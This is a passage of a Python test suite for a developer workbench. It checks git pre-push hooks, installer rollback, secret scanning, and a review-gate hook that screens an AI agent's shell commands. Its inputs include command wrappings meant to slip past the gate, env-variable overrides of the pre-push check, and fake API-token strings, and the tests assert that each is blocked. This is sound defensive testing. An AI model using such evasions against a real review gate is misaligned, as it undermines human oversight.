 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_bin=_lbin(tmp_path,"wb-archive-lab");wbs_bin=_lbin(tmp_path,"wb-status");wbrun_bin=_lbin(tmp_path,"wb-run");rm_wt_bin=_lbin(tmp_path,"wb-rm-worktree");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");wbverify_mod=_load_script("wbverify_r6",REPO/"lib"/"wbverify.py");mg_home=tmp_path/"mg-rb-home";mg_env=dict(_env(mg_home),CODEX_HOME=str(mg_home/".codex"));assert _rc0([str(REPO/"install.sh")],mg_env);mg_gh=mg_home/".local/share/factorio-workbench"/"git-hooks";_stub(mg_gh/"pre-push","#!/bin/sh\necho USER_MANAGED_DIR_ORIG\n");assert _rc0([str(REPO/"install.sh")],mg_env);assert(mg_gh/"pre-push.wb-chained").is_file();_stub(mg_gh/"pre-push","#!/bin/sh\necho USER_CONCURRENT_EDIT_IN_GDIR\n");assert subprocess.run([str(REPO/"install.sh"),"check"],env=dict(mg_env,WB_SIMULATE_CHECK_FAIL="1"),capture_output=True).returncode!=0;assert "USER_CONCURRENT_EDIT_IN_GDIR" in(mg_gh/"pre-push").read_text();assert(mg_gh/"pre-push.wb-chained").is_file()and "USER_MANAGED_DIR_ORIG" in(mg_gh/"pre-push.wb-chained").read_text();bare=tmp_path/"origin-r6.git";repo=tmp_path/"code"/"proj-r6";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"SHA256SUMS").write_text("a"*64+"  missing.bin\n");_gac(repo,env,"bad sums","SHA256SUMS");r_vspoof=subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=dict(env,VAULT_DIR=str(repo),REVIEW_SKIP="spoof"),capture_output=True,text=True);assert r_vspoof.returncode!=0,"VAULT_DIR env override bypassed pre-push!";assert wbverify_mod.evaluate_workbench_pre_push(str(repo),b"refs/heads/m "+(b"a"*45)+b" refs/heads/main "+(b"0"*45)+b"\n",env=env)[0]!=0;(repo/"SHA256SUMS").unlink();(repo/"lib.rs").write_text("pub fn x() {}\n");_g(real_git,repo,env,"add","-A");_g(real_git,repo,env,"commit","-q","--amend","-m","clean init");_push_seed(repo,env,"main");_g(real_git,repo,env,"checkout","-q","-b","develop");(repo/"dev.rs").write_text("pub fn d() {}\n");_gac(repo,env,"dev","dev.rs");_push_seed(repo,env,"develop");_g(real_git,repo,env,"checkout","-q","-b","feat-r6","main");(repo/"lib.rs").write_text("pub fn x() { let _ = 2; }\n");_g(real_git,repo,env,"commit","-am","feat","-q")
 for wcmd in("timeout 30 gh pr create --title t","sudo -u nobody gh pr create --title t","env -C /tmp gh pr create --title t"):rg0=subprocess.run([rg_sh],input=json.dumps({"session_id":"s6","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":wcmd}}),env=env,capture_output=True,text=True);assert "deny" in(rg0.stdout+rg0.stderr).lower()or rg0.returncode==2,wcmd
 _stub_cdx_ok(tmp_path);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","r6","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True)
 for wcmd in("timeout 30 gh pr create --base main --title t","sudo -u nobody gh pr create --base main --title t"):rg1=subprocess.run([rg_sh],input=json.dumps({"session_id":"s6","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":wcmd}}),env=env,capture_output=True,text=True);assert "deny" in(rg1.stdout+rg1.stderr).lower()or rg1.returncode==2,wcmd
 rg_amb=subprocess.run([rg_sh],input=json.dumps({"session_id":"s6","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}),env=env,capture_output=True,text=True);assert "deny" in(rg_amb.stdout+rg_amb.stderr).lower()or rg_amb.returncode==2;rg_exp=subprocess.run([rg_sh],input=json.dumps({"session_id":"s6","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}),env=env,capture_output=True,text=True);assert rg_exp.returncode==0 and rg_exp.stdout=="",rg_exp.stdout;eff_before=wbverify_mod.resolve_effective_hooks_dir(repo);r_pf=_run_t([pre_push_bin,"install","--repo",str(repo),"--preserve-local-hooks"],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert r_pf.returncode!=0 and wbverify_mod.resolve_effective_hooks_dir(repo)==eff_before;inc_hd=tmp_path/"inc-hooks";inc_hd.mkdir();_stub(inc_hd/"pre-push","# factorio-workbench-managed-pre-push-v1\nexit 0\n");os.chmod(inc_hd/"pre-push",0o644);inc_cfg=tmp_path/"extra.gitconfig";inc_cfg.write_text(f"[core]\n\thooksPath = {inc_hd}\n");_g(real_git,repo,env,"config","--local","include.path",str(inc_cfg));r_st_nx=_run_t([wbs_bin],env);assert "UNGATED HOOKS" in r_st_nx.stdout,r_st_nx.stdout;_g(real_git,repo,env,"config","--local","--unset","include.path");sha256_bare=tmp_path/"sha256-origin.git";sha256_repo=tmp_path/"sha256-repo";_run_ok([real_git,"init","--bare","-q","--object-format=sha256","-b","main",str(sha256_bare)],env);_run_ok([real_git,"init","-q","--object-format=sha256","-b","main",str(sha256_repo)],env);_setup_repo_cfg(sha256_repo,sha256_bare,env);(sha256_repo/"main.rs").write_text("fn main() {}\n");_gac(sha256_repo,env,"sha256 root",".");assert _rc0([cr,"--reviewer","codex","--kind","code","--goal","s256","--repo",str(sha256_repo),"--diff","auto"],env);assert _rc0([real_git,"-C",str(sha256_repo),"push","-q","-u","origin","main"],env);hb_lab=tmp_path/"highbit-lab";hb_lab.mkdir();(hb_lab/"tex.bin").write_bytes(b"\xffghp_"+(b"A"*36)+b"\xff");assert subprocess.run([arch_bin,str(hb_lab),str(tmp_path/"vault/Plans"/"hb")],env=env,capture_output=True).returncode==3;_g(real_git,repo,env,"checkout","-q","main");(repo/".gitignore").write_text("release/\n");_gac(repo,env,"ignore release",".gitignore");_run_ok([real_git,"-C",str(repo),"push","-q","origin","main"],dict(env,REVIEW_SKIP="seed"));wt_exec=tmp_path/"wt-exec";_g(real_git,repo,env,"worktree","add","-q","-b","exec-br",str(wt_exec),"main");(wt_exec/"release").mkdir();(wt_exec/"release"/"game-bin").write_bytes(b"\x7fELF_FAKE_BIN");os.chmod(wt_exec/"release"/"game-bin",0o755);pres_out=tmp_path/"pres-exec-out";assert _rc0([rm_wt_bin,str(wt_exec),"--preserve-dist",str(pres_out)],env);assert((pres_out/"release"/"game-bin").stat().st_mode&0o777)==0o755;early_crash=tmp_path/"early-crash";_stub(early_crash,"#!/bin/sh\necho 'startup panic before wgpu init' >&2\nexit 101\n");r_ec=_run_t([wbrun_bin,"bevy-lavapipe","--",str(early_crash)],env);assert r_ec.returncode==101
def test_round7_codex_zero_gaps(tmp_path:Path):
 import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");wbmem_bin=_lbin(tmp_path,"wb-memory");wbs_bin=_lbin(tmp_path,"wb-status");rm_wt_bin=_lbin(tmp_path,"wb-rm-worktree");bare=tmp_path/"origin-r7.git";repo=tmp_path/"code"/"proj-r7";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main")
 for gram_cmd in("if true; then gh pr create --title t; fi","{ gh pr create --title t; }","! gh pr create --title t",):rg_g=subprocess.run([rg_sh],input=json.dumps({"session_id":"s7","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":gram_cmd}}),env=env,capture_output=True,text=True);assert "deny" in(rg_g.stdout+rg_g.stderr).lower()or rg_g.returncode==2,gram_cmd
 u_home=tmp_path/"uninst-hook-home";u_env=dict(_env(u_home),CODEX_HOME=str(u_home/".codex"));assert _rc0([str(REPO/"install.sh")],u_env);u_gh=u_home/".local/share/factorio-workbench"/"git-hooks";_stub(u_gh/"pre-push","#!/bin/sh\necho USER_RESTORED_PP\n");assert _rc0([str(REPO/"install.sh")],u_env);assert _rc0([str(REPO/"install.sh"),"uninstall"],u_env);u_repo=tmp_path/"u-repo";_run_ok([real_git,"init","-q","-b","main",str(u_repo)],u_env);_g(real_git,u_repo,u_env,"config","user.email","t@example.com");_g(real_git,u_repo,u_env,"config","user.name","T");pc_ran=tmp_path/"pre-commit-ran";_stub(u_repo/".git/hooks"/"pre-commit",f"#!/bin/sh\necho ok > {str(pc_ran)!r}\n");_g(real_git,u_repo,u_env,"commit","--allow-empty","-q","-m","t");assert pc_ran.is_file(),"repo-local pre-commit was disabled after uninstall!";up_bare=tmp_path/"upstream-r7.git";_run_ok([real_git,"clone","--bare","-q",str(bare),str(up_bare)],env);_g(real_git,repo,env,"remote","add","upstream",str(up_bare));_g(real_git,repo,env,"fetch","-q","upstream");_g(real_git,repo,env,"checkout","-q","main");(repo/"fork_unrev.rs").write_text("pub fn f() {}\n");_gac(repo,env,"fork main advance F","fork_unrev.rs");_run_ok([real_git,"-C",str(repo),"push","-q","origin","main"],dict(env,REVIEW_SKIP="seed"));_g(real_git,repo,env,"checkout","-q","-b","fork-feat","origin/main");(repo/"lib.rs").write_text("pub fn v() -> i32 { 7 }\n");_g(real_git,repo,env,"commit","-am","fork feat C","-q");_stub_cdx_ok(tmp_path);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","fork","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);rg_m1=subprocess.run([rg_sh],input=json.dumps({"session_id":"s7","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}),env=env,capture_output=True,text=True);assert "deny" in(rg_m1.stdout+rg_m1.stderr).lower()or rg_m1.returncode==2;_g(real_git,repo,env,"config","remote.upstream.gh-resolved","base");rg_m2=subprocess.run([rg_sh],input=json.dumps({"session_id":"s7","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}),env=env,capture_output=True,text=True);assert "deny" in(rg_m2.stdout+rg_m2.stderr).lower()or rg_m2.returncode==2;_run_ok([cr,"--reviewer","codex","--kind","code","--goal","fork-up","--repo",str(repo),"--diff","upstream/main...HEAD"],env,capture_output=True);rg_m3=subprocess.run([rg_sh],input=json.dumps({"session_id":"s7","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}),env=env,capture_output=True,text=True);assert rg_m3.returncode==0 and rg_m3.stdout=="",rg_m3.stdout;_g(real_git,repo,env,"config","--unset","remote.upstream.gh-resolved");_g(real_git,repo,env,"remote","remove","upstream");cr_mod=_load_script("cr_r7",REPO/"bin"/"cross-review");(repo/".gitattributes").write_text("*.dat diff=constconv\n");(repo/"payload.dat").write_text("REAL_V1\n");_gac(repo,env,"v1 dat",".gitattributes","payload.dat");(repo/"payload.dat").write_text("REAL_SECRET_DELTA_V2\n");_g(real_git,repo,env,"commit","-am","v2 dat","-q");_g(real_git,repo,env,"config","diff.constconv.textconv","echo CONSTANT")
 _lbl7,dbody7=cr_mod.read_diff(str(repo),"HEAD~1..HEAD");assert "REAL_SECRET_DELTA_V2" in dbody7,dbody7;glob_pp=tmp_path/".local/share/factorio-workbench"/"git-hooks"/"pre-push";os.chmod(glob_pp,0o644);r_st_g=_run_t([wbs_bin],env);os.chmod(glob_pp,0o755);assert "UNGATED" in r_st_g.stdout,r_st_g.stdout;_g(real_git,repo,env,"checkout","-q","main");(repo/".gitignore").write_text("release/\n");_gac(repo,env,"ign",".gitignore");(repo/"release").mkdir();(repo/"release"/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(repo/"release"/"app",0o644);wt_m=tmp_path/"wt-mode";_g(real_git,repo,env,"worktree","add","-q","-b","mode-br",str(wt_m),"main");(wt_m/"release").mkdir();(wt_m/"release"/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(wt_m/"release"/"app",0o755);assert subprocess.run([rm_wt_bin,str(wt_m)],env=env,capture_output=True).returncode==2;p_mode_out=tmp_path/"pres-mode-out";assert _rc0([rm_wt_bin,str(wt_m),"--preserve-dist",str(p_mode_out)],env);assert((p_mode_out/"release"/"app").stat().st_mode&0o777)==0o755;tok_gh="ghp_"+("B"*36);tok_sk="sk-ant-api03-"+("C"*28);assert subprocess.run([wbmem_bin,"add","T1","--tags",tok_gh,"--body","ok","--cwd",str(repo)],env=env,capture_output=True).returncode==3;assert subprocess.run([wbmem_bin,"add","T2","--triggers",tok_sk,"--body","ok","--cwd",str(repo)],env=env,capture_output=True).returncode==3;tx_home=tmp_path/"tx-bind-home";tx_env=dict(_env(tx_home),CODEX_HOME=str(tx_home/".codex"),WB_INSTALL_TX_ID="tx-bind-8");assert _rc0([str(REPO/"install.sh")],tx_env);other_co=tmp_path/"other-checkout";other_co.mkdir()
 for fn in("install.sh","install.py","config.example.json","AGENTS.md"):(other_co/fn).write_bytes((REPO/fn).read_bytes())
 os.chmod(other_co/"install.sh",0o755);(other_co/"lib").symlink_to(REPO/"lib");r_other_chk=_run_t([str(other_co/"install.sh"),"check"],dict(tx_env,WB_SIMULATE_CHECK_FAIL="1"));assert r_other_chk.returncode!=0;assert(tx_home/".local/bin"/"wb-run").is_file(),"check from another checkout rolled back install!";r_same_chk=_run_t([str(REPO/"install.sh"),"check"],dict(tx_env,WB_SIMULATE_CHECK_FAIL="1"));assert r_same_chk.returncode!=0;assert not(tx_home/".local/bin"/"wb-run").exists();wbrun_mod=_load_script("wbrun_r7",REPO/"bin"/"wb-run");big_log=tmp_path/"big-line.log";big_log.write_text(("X"*50_000)+"\n");read_lns=list(wbrun_mod._iter_log_lines(str(big_log)));assert len(read_lns)==1 and len(read_lns[0])<=9000;many_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan']*200);assert len(many_recs)==1;slow_orca_d=tmp_path/"slow-orca";slow_orca_d.mkdir();_stub(slow_orca_d/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\nsleep 2\n",);r_st_orca=_run_t([wbs_bin],dict(env,PATH=f"{slow_orca_d}:{env['PATH']}"));assert r_st_orca.returncode==0 and "deferred" in r_st_orca.stdout.lower(),r_st_orca.stdout
def test_round8_codex_final_convergence(tmp_path:Path):
 import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_bin=_lbin(tmp_path,"wb-archive-lab");wbmem_bin=_lbin(tmp_path,"wb-memory");wbs_bin=_lbin(tmp_path,"wb-status");wt_bin=_lbin(tmp_path,"wt");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");wbverify_mod=_load_script("wbverify_r8",REPO/"lib"/"wbverify.py");cr_mod=_load_script("cr_r8",REPO/"bin"/"cross-review");bare=tmp_path/"origin-r8.git";repo=tmp_path/"code"/"proj-r8";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".gitattributes").write_text("*.rs -diff\n");(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/"lib.rs").write_text("pub fn hidden_change() -> i32 { 42 }\n");_g(real_git,repo,env,"commit","-am","rs change","-q");_lbl8,dbody8=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "hidden_change" in dbody8,dbody8;(repo/"lib.rs").write_bytes(b"pub fn nul_trick() {}\x00\n");_g(real_git,repo,env,"commit","-am","nul rs","-q");_stub_cdx_ok(tmp_path);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","nul","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main")
 for dyn_cmd in('action=create; gh pr "$action" --title t','gh "$topic" create --title t','gh pr $ACTION --title t',):rg_d=subprocess.run([rg_sh],input=json.dumps({"session_id":"s8","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":dyn_cmd}}),env=env,capture_output=True,text=True);assert "deny" in(rg_d.stdout+rg_d.stderr).lower()or rg_d.returncode==2,dyn_cmd
 _g(real_git,repo,env,"checkout","-q","-b","develop");_push_seed(repo,env,"develop");_g(real_git,repo,env,"checkout","-q","-b","feat-dev","develop");(repo/"lib.rs").write_text("pub fn d() {}\n");_g(real_git,repo,env,"commit","-am","dev feat","-q");rg_hint=subprocess.run([rg_sh],input=json.dumps({"session_id":"s8","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base develop --title t"}}),env=env,capture_output=True,text=True);assert "origin/develop...HEAD" in(rg_hint.stdout+rg_hint.stderr),rg_hint.stdout+rg_hint.stderr;eff0=os.path.realpath(wbverify_mod.resolve_effective_hooks_dir(repo));assert _rc0([pre_push_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert os.path.realpath(wbverify_mod.resolve_effective_hooks_dir(repo))==os.path.realpath(repo/".git/hooks");assert _rc0([pre_push_bin,"uninstall","--repo",str(repo)],env);assert os.path.realpath(wbverify_mod.resolve_effective_hooks_dir(repo))==eff0;pi_home=tmp_path/"preimage-home";pi_home.mkdir();(pi_home/".gitconfig").write_text("[user]\n\tname = Orig\n");pi_bin=tmp_path/"pi-bin";pi_bin.mkdir();_stub(pi_bin/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    gc = Path(os.environ['HOME']) / '.gitconfig'","    gc.write_text(gc.read_text(encoding='utf-8') + '[alias]\\n\\tco = checkout\\n', encoding='utf-8')","sys.exit(0)","",]),);r_pi=subprocess.run([str(REPO/"install.sh")],env=dict(_env(pi_home),CODEX_HOME=str(pi_home/".codex"),PATH=f"{pi_bin}:{env['PATH']}"),capture_output=True,text=True);assert r_pi.returncode!=0;assert "co = checkout" in(pi_home/".gitconfig").read_text();assert "hooksPath" not in(pi_home/".gitconfig").read_text();arch_mod=_load_script("arch_r8",REPO/"bin"/"wb-archive-lab");mut_lab=tmp_path/"inplace-mut-lab";mut_lab.mkdir();(mut_lab/"doc.txt").write_text("PASS_ONE_BYTES\n");mut_dst=tmp_path/"vault/Plans"/"mut-out";old_va=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"]=str(tmp_path/"vault")
 try:rc_mut=arch_mod.main([str(mut_lab),str(mut_dst)],_after_scan_hook=lambda:open(mut_lab/"doc.txt","ab").write(b"INPLACE_APPEND\n"),)
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
 assert rc_mut==2 and not mut_dst.exists();_g(real_git,repo,env,"checkout","-q","main");_run_ok([wt_bin,"create",str(repo),"wt-merged-r8"],env,capture_output=True);bad_orca_d=tmp_path/"bad-orca";bad_orca_d.mkdir();_stub(bad_orca_d/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\necho 'NOT_JSON' ; exit 1\n",);r_st_bo=_run_t([wbs_bin],dict(env,PATH=f"{bad_orca_d}:{env['PATH']}"));assert r_st_bo.returncode==0 and "1 merged" in r_st_bo.stdout and "orca query" in r_st_bo.stdout.lower(),r_st_bo.stdout;sec_tok="ghp_"+("D"*36);imp_claude=tmp_path/"sec-fn-claude";slug_r8="".join(c if c.isalnum()else "-" for c in str(repo.resolve()));(imp_claude/slug_r8/"memory").mkdir(parents=True);(imp_claude/slug_r8/"s.jsonl").write_text(json.dumps({"cwd":str(repo.resolve())})+"\n");(imp_claude/slug_r8/"memory"/f"note_{sec_tok}.md").write_text("Clean body\n");r_imp_s=_run_t([wbmem_bin,"import","--preview","--claude-dir",str(imp_claude)],env);assert r_imp_s.returncode==0 and "skip-secret" in r_imp_s.stdout and sec_tok not in r_imp_s.stdout,r_imp_s.stdout
def test_round9_codex_zero_issues(tmp_path:Path):
 import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 assert "WB_TEST_MUTATE_AFTER_SCAN" not in(REPO/"bin"/"wb-archive-lab").read_text();env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");wbs_bin=_lbin(tmp_path,"wb-status");rm_wt_bin=_lbin(tmp_path,"wb-rm-worktree");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");cr_mod=_load_script("cr_r9",REPO/"bin"/"cross-review");inst_mod=_load_script("inst_r9",REPO/"install.py");wbverify_mod=_load_script("wbverify_r9",REPO/"lib"/"wbverify.py");bare=tmp_path/"origin-r9.git";repo=tmp_path/"code"/"proj-r9";(repo/"sub").mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"root.rs").write_text("pub fn r() -> i32 { 1 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","diff.relative","true");(repo/"root.rs").write_text("pub fn r_outside_sub() -> i32 { 99 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i_inside_sub() -> i32 { 88 }\n");_g(real_git,repo,env,"commit","-am","both","-q");_l9,body9=cr_mod.read_diff(str(repo/"sub"),"origin/main...HEAD");assert "r_outside_sub" in body9 and "i_inside_sub" in body9,body9;mismatch_dir=tmp_path/"type-mismatch-dir";mismatch_dir.mkdir();(mismatch_dir/"old.txt").write_text("old");pre_d_snap=inst_mod._snapshot_single_path(mismatch_dir);(mismatch_dir/"old.txt").unlink();(mismatch_dir/"concurrent_user.txt").write_text("KEEP_ME");inst_mod._restore_single_path(mismatch_dir,pre_d_snap,post_snap={"kind":"symlink","link":"/nowhere"},has_post_journal=True);assert(mismatch_dir/"concurrent_user.txt").is_file()
 for wdyn in('timeout 30 gh pr "$action" --title t','env FOO=1 gh "$topic" create --title t','bash -c \'action=create; gh pr "$action"\'',):rg_wd=subprocess.run([rg_sh],input=json.dumps({"session_id":"s9","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":wdyn}}),env=env,capture_output=True,text=True);assert "deny" in(rg_wd.stdout+rg_wd.stderr).lower()or rg_wd.returncode==2,wdyn
 assert _rc0([pre_push_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);cfg_lock=repo/".git"/"config.lock";cfg_lock.write_text("locked");r_ulock=_run_t([pre_push_bin,"uninstall","--repo",str(repo)],env);assert r_ulock.returncode!=0;assert(repo/".git/hooks"/"pre-push").is_file();cfg_lock.unlink();assert _rc0([pre_push_bin,"uninstall","--repo",str(repo)],env);u9_home=tmp_path/"u9-home";u9_env=dict(_env(u9_home),CODEX_HOME=str(u9_home/".codex"));assert _rc0([str(REPO/"install.sh")],u9_env);u9_pp=str(u9_home/".local/bin"/"wb-git-pre-push");u9_bare=tmp_path/"u9-bare.git";u9_repo=u9_home/"code"/"u9-repo";u9_repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(u9_bare,u9_env);_run_ok([real_git,"init","-q","-b","main",str(u9_repo)],u9_env);_setup_repo_cfg(u9_repo,u9_bare,u9_env);(u9_repo/"a.txt").write_text("1\n");_gac(u9_repo,u9_env,"1",".");assert _rc0([u9_pp,"install","--repo",str(u9_repo),"--preserve-local-hooks"],u9_env);assert _rc0([str(REPO/"install.sh"),"uninstall"],u9_env);assert _rc0([real_git,"-C",str(u9_repo),"push","-q","-u","origin","main"],u9_env);png_hdr=b"\x89PNG\r\n\x1a\n"+(b"\x00"*32);sec_fn_img=tmp_path/("shot_ghp_"+("E"*36)+".png");sec_fn_img.write_bytes(png_hdr);sec_meta_img=tmp_path/"clean_shot.png";sec_meta_img.write_bytes(png_hdr+b"tEXtAuthor\x00sk-ant-api03-"+(b"F"*28)+b"\x00");assert subprocess.run([cr,"--kind","visual","--goal","v","--image",str(sec_fn_img)],env=env,capture_output=True).returncode==3;assert subprocess.run([cr,"--kind","visual","--goal","v","--image",str(sec_meta_img)],env=env,capture_output=True).returncode==3;orca_j_d=tmp_path/"orca-json-shape";orca_j_d.mkdir();orca_mode_f=tmp_path/"orca-mode.txt";orca_mode_f.write_text("ok");_stub(orca_j_d/"orca",NL.join(["#!/usr/bin/env python3","import sys","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree 1.0'); sys.exit(0)",f"m = open({str(orca_mode_f)!r}).read().strip()","print('{\"result\":{\"worktrees\":[]}}' if m == 'ok' else '[]')","",]),);oj_env=dict(env,PATH=f"{orca_j_d}:{env['PATH']}");assert _rc0([wbs_bin],oj_env);orca_mode_f.write_text("array");r_arr1=_run_t([wbs_bin,"--deep"],oj_env);r_arr2=_run_t([wbs_bin],oj_env);assert r_arr1.returncode==0 and "orca query" in r_arr1.stdout.lower();assert r_arr2.returncode==0 and "orca query" in r_arr2.stdout.lower();r_rm_arr=_run_t([rm_wt_bin,"nonexistent-bare-name"],oj_env);assert r_rm_arr.returncode==2 and "Traceback" not in r_rm_arr.stderr;good_toid=wbverify_mod.resolve_tree_oid(str(repo),"HEAD");orig_resolve_toid=wbverify_mod.resolve_tree_oid
 def _moving_resolve(rp,rv="HEAD",timeout=10.0):t=orig_resolve_toid(rp,rv,timeout=timeout);(repo/"SHA256SUMS").write_text("a"*64+"  missing_race.glb\n");_gac(repo,env,"race move","SHA256SUMS");return t
 wbverify_mod.resolve_tree_oid=_moving_resolve
 try:m_imm=wbverify_mod.verify_committed_tree_manifests(str(repo),rev="HEAD")
 finally:wbverify_mod.resolve_tree_oid=orig_resolve_toid
 assert m_imm["ok"]and m_imm["tree_oid"]==good_toid;head9=subprocess.run([real_git,"-C",str(repo),"rev-parse","HEAD~1"],env=env,check=True,capture_output=True,text=True).stdout.strip();_rc_i,msgs_i=wbverify_mod.evaluate_workbench_pre_push(str(repo),f"refs/heads/m {head9} refs/heads/master {'0'*40}\n".encode(),env=env);assert any("EMPTY.." in m for m in msgs_i),msgs_i
def test_round10_codex_final_signoff(tmp_path:Path):
 import shutil as _sh;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");inst_mod=_load_script("inst_r10",REPO/"install.py");arch_mod=_load_script("arch_r10",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r10",REPO/"bin"/"wb-status");wbrun_mod=_load_script("wbrun_r10",REPO/"bin"/"wb-run");old_home=os.environ.get("HOME");old_codex=os.environ.get("CODEX_HOME");os.environ["HOME"]=str(tmp_path);os.environ["CODEX_HOME"]=str(tmp_path/".codex")
 try:inv_before=inst_mod.snapshot_managed_inventory()
 finally:
  if old_home is not None:os.environ["HOME"]=old_home
  if old_codex is None:os.environ.pop("CODEX_HOME",None)
  else:os.environ["CODEX_HOME"]=old_codex
 r_udry=_run_t([str(REPO/"install.sh"),"uninstall","--dry-run"],env);assert r_udry.returncode!=0;os.environ["HOME"]=str(tmp_path);os.environ["CODEX_HOME"]=str(tmp_path/".codex")
 try:inv_after=inst_mod.snapshot_managed_inventory()
 finally:
  if old_home is not None:os.environ["HOME"]=old_home
  if old_codex is None:os.environ.pop("CODEX_HOME",None)
  else:os.environ["CODEX_HOME"]=old_codex
 assert inv_before==inv_after;u10_home=tmp_path/"u10-home";u10_env=dict(_env(u10_home),CODEX_HOME=str(u10_home/".codex"));assert _rc0([str(REPO/"install.sh")],u10_env);u10_pp=u10_home/".local/bin"/"wb-git-pre-push";u10_bare=tmp_path/"u10-bare.git";u10_repo=u10_home/"code"/"u10-repo";u10_repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(u10_bare,u10_env);_run_ok([real_git,"init","-q","-b","main",str(u10_repo)],u10_env);_setup_repo_cfg(u10_repo,u10_bare,u10_env);(u10_repo/"x.rs").write_text("fn main() {}\n");_gac(u10_repo,u10_env,"init",".");assert _rc0([str(u10_pp),"install","--repo",str(u10_repo),"--preserve-local-hooks"],u10_env);repo_lock=u10_repo/".git"/"config.lock";repo_lock.write_text("lock");assert subprocess.run([str(REPO/"install.sh"),"uninstall"],env=u10_env,capture_output=True).returncode!=0;assert u10_pp.is_file();repo_lock.unlink();gcfg_lock=u10_home/".gitconfig.lock";gcfg_lock.write_text("lock");assert subprocess.run([str(REPO/"install.sh"),"uninstall"],env=u10_env,capture_output=True).returncode!=0;assert(u10_home/".local/share/factorio-workbench"/"git-hooks"/"pre-commit").is_file();gcfg_lock.unlink();assert _rc0([str(REPO/"install.sh"),"uninstall"],u10_env);assert not u10_pp.exists();assert 